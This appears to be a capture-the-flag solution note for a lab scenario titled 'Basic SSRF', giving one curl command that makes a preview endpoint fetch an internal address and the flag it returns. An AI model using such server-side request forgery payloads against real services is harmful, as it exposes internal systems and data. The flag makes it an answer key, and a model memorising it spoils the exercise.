# Scenario 074 — Basic SSRF

```
curl 'http://localhost:8074/preview?url=http://127.0.0.1:9000/flag'
```
Returns `FLAG{adccea50ac9d739b38605e61cd1e211b}`.
